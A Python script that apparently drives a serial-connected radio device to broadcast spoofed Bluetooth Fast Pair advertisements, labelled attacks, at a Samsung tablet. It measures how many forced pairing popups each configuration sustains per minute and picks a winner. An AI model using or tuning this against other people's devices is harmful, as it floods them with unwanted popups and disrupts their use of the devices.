#!/usr/bin/env python3
"""Sustain head-to-head on the Galaxy Tab (SM-X238U, One UI 8.5): watch cards 0x0B vs
earbud 0x07, both at the Pixel equilibrium pacing 50s/30s, 5 min each. Measures Fast Pair
popup DECISIONS/min ("should trigger a half sheet") + HalfSheetActivity presence, binned
per minute to show sustain shape. Clean reputation per config. ntfy each result + verdict.
"""
import time, subprocess, serial, os, re

PORT="COM22"; TAB="R5GL556W7ZW"
ADB=r"C:\Users\Timot\AppData\Local\Microsoft\WinGet\Packages\Google.PlatformTools_Microsoft.Winget.Source_8wekyb3d8bbwe\platform-tools\adb.exe"
NTFY="ntfy.sh/gfhb-drones-48c5978f93e6d148"
WINDOW=300; POLL=6; BURST=50; QUIET=30; CAST=3

# (label, attack)
CONFIGS=[("Watch cards 0x0B", 0x0B), ("Earbuds 0x07", 0x07)]

def ntfy(m,t="Samsung sustain",p=None):
    try:
        a=["curl","-s","-m","15",NTFY,"-H",f"Title: {t}","-d",m]
        if p: a[5:5]=["-H",f"Priority: {p}"]
        subprocess.run(a,stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
    except Exception: pass
def sh(*a): subprocess.run([ADB,"-s",TAB,*a],stdout=subprocess.DEVNULL,stderr=subprocess.DEVNULL)
def out(*a): return subprocess.run([ADB,"-s",TAB,*a],stdout=subprocess.PIPE,text=True,errors="replace").stdout
def fr(p):
    b=bytes([0xAA,1,0,0,1,len(p)&0xFF,len(p)>>8])+p;x=0
    for z in b: x^=z
    return b+bytes([x])

s=serial.Serial(PORT,115200,timeout=0.3); time.sleep(3.0); s.reset_input_buffer()
def send(f): s.write(f); s.flush(); time.sleep(0.3)

ntfy(f"START sustain head-to-head: Watch 0x0B vs Earbud 0x07, {BURST}/{QUIET} pacing, {WINDOW//60}min each.")
results=[]
try:
    for (label,attack) in CONFIGS:
        print(f"\n=== {label} {BURST}/{QUIET} {WINDOW//60}min ===",flush=True)
        sh("shell","am","force-stop","com.google.android.gms")
        sh("shell","svc","power","stayon","true")
        sh("shell","input","keyevent","KEYCODE_WAKEUP"); sh("shell","wm","dismiss-keyguard")
        sh("shell","svc","bluetooth","disable"); time.sleep(3); sh("shell","svc","bluetooth","enable"); time.sleep(12)
        sh("logcat","-c")
        send(fr(bytes([0x7A,20,CAST,0,4,45,BURST,QUIET,0])))
        send(fr(bytes([0x77,attack])))
        hs_polls=0; npolls=0; t0=time.time()
        while time.time()-t0<WINDOW:
            time.sleep(POLL); npolls+=1
            if out("shell","dumpsys","window","windows").count("HalfSheetActivity")>0: hs_polls+=1
        send(fr(bytes([0x78])))
        lc=out("logcat","-d","-v","time")
        # count + per-minute bins of popup decisions
        mins=[0]*((WINDOW//60)+1)
        total=0
        for ln in lc.splitlines():
            if "should trigger a half sheet" in ln.lower():
                total+=1
                m=re.match(r"\d\d-\d\d (\d\d):(\d\d):(\d\d)", ln)
                if m:
                    sec=int(m.group(2))*60+int(m.group(3))
                    b=((sec-int(time.strftime("%M",time.localtime(t0)))*60-int(time.strftime("%S",time.localtime(t0))))//60)
                    if 0<=b<len(mins): mins[b]+=1
        rate=total/(WINDOW/60)
        msg=(f"{label}: {total} popups in {WINDOW//60}min = {rate:.1f}/min ; "
             f"half-sheet present {hs_polls}/{npolls} polls ; per-min {mins}")
        print(msg,flush=True); ntfy(msg)
        results.append((label,total,rate,hs_polls,npolls))
finally:
    try: send(fr(bytes([0x78]))); s.close()
    except Exception: pass

if results:
    best=max(results,key=lambda r:r[1])
    summary="WINNER: %s at %.1f popups/min. "%(best[0],best[2]) + " | ".join(f"{r[0]}={r[2]:.1f}/min" for r in results)
else:
    summary="Sustain sweep produced no results."
print("\n"+summary,flush=True); ntfy(summary,p="high")
